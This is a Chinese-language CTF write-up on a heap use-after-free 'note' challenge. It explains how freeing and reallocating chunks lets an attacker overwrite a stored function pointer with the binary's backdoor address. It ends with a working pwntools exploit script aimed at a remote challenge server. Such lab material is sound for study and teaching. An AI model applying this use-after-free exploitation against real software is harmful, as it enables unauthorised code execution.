- [[#先查看程序反编译结果|先查看程序反编译结果]]
- [[#过程分析|过程分析]]
- [[#exp:|exp:]]


![Pasted image 20260817171120.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260817171120.png>)


# 先查看程序反编译结果

![Pasted image 20260817171203.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260817171203.png>)

这里能发现这个程序是先申请一个大小为8字节的堆块来存储后续print_note函数所使用的puts函数的
![Pasted image 20260817171238.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260817171238.png>)

也就是说如果我们能用某种方法在这个第一个8字节堆块中写入程序自带的后门函数就能成功执行了

![Pasted image 20260817171323.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260817171323.png>)

# 过程分析

先申请两个堆块，可以看到程序果然存在四个堆块

![Pasted image 20260817171411.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260817171411.png>)

再依次释放这两个堆块

![Pasted image 20260817171457.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260817171457.png>)

接着又申请一个大小为8字节的堆块，由于用于存储函数的两个小堆块也属于堆，所以只要申请大小合适就会被分配出去，这里我们申请8字节，由于程序本身会申请一个8字节的堆来存储函数，所以是先分配出chunk2，再分配出chunk0，这时候我们写入的地址会被存进chunk0中，这时候再print chunk0 就能执行chunk0所保存的函数

![Pasted image 20260817171759.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260817171759.png>)


# exp:


```python
from pwn import *

context.arch = 'i386'
context.os = 'linux'
context.log_level = 'debug'

p=remote("c9f86758b382ec40eebbbb71.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="c9f86758b382ec40eebbbb71.tcp-ctf2.dasctf.com")
# p = process('./d')
e = ELF('./d')

def add(size,content):
    p.sendlineafter(b'Your choice :', b'1')
    p.sendlineafter(b'Note size :', str(size).encode())
    p.sendlineafter(b'Content :',content)
    p.recvuntil(b'Success')

def delete(index):
    p.sendlineafter(b'Your choice :', b'2')
    p.sendlineafter(b'Index :', str(index).encode())
    p.recvuntil(b'Success')

def dump(index):
    p.sendlineafter(b'Your choice :', b'3')
    p.sendlineafter(b'Index :',str(index).encode())

magic=0x08048945
add(30,"HAPPY")
add(30,"HAPPY")
delete(0)
delete(1)
add(8,p32(magic))
dump(0)

p.interactive()

```